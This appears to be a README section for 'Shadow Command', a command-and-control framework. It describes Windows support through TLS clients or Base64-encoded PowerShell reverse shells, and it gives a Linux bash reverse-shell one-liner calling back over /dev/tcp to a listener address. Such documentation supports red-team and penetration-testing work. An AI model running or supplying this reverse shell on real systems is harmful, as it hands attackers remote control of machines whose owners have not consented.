## Operating System Support

**Shadow Command** supports both **Windows** and **Linux** operating systems.

---

### 🪟 Windows

- Encrypted **TLS connection** using the client built via the Shadow Command C2 interface.  
- Plain text connection using a **Base64-encoded PowerShell reverse shell** from [revshells.com](https://www.revshells.com).
<img width="1000" height="500" alt="image" src="https://github.com/user-attachments/assets/b5d6328a-c41a-4922-914f-f629b13df4dc" />

> ⚠️ Currently, only **Base64-encoded PowerShell reverse shells** are officially supported on Windows.  
Using other PowerShell reverse shells may result in unexpected behaviour or connection failures.

---

### 🐧 Linux

Shadow Command supports most common Linux reverse shells.

Example:

```bash
sh -i >& /dev/tcp/192.168.159.130/443 0>&1
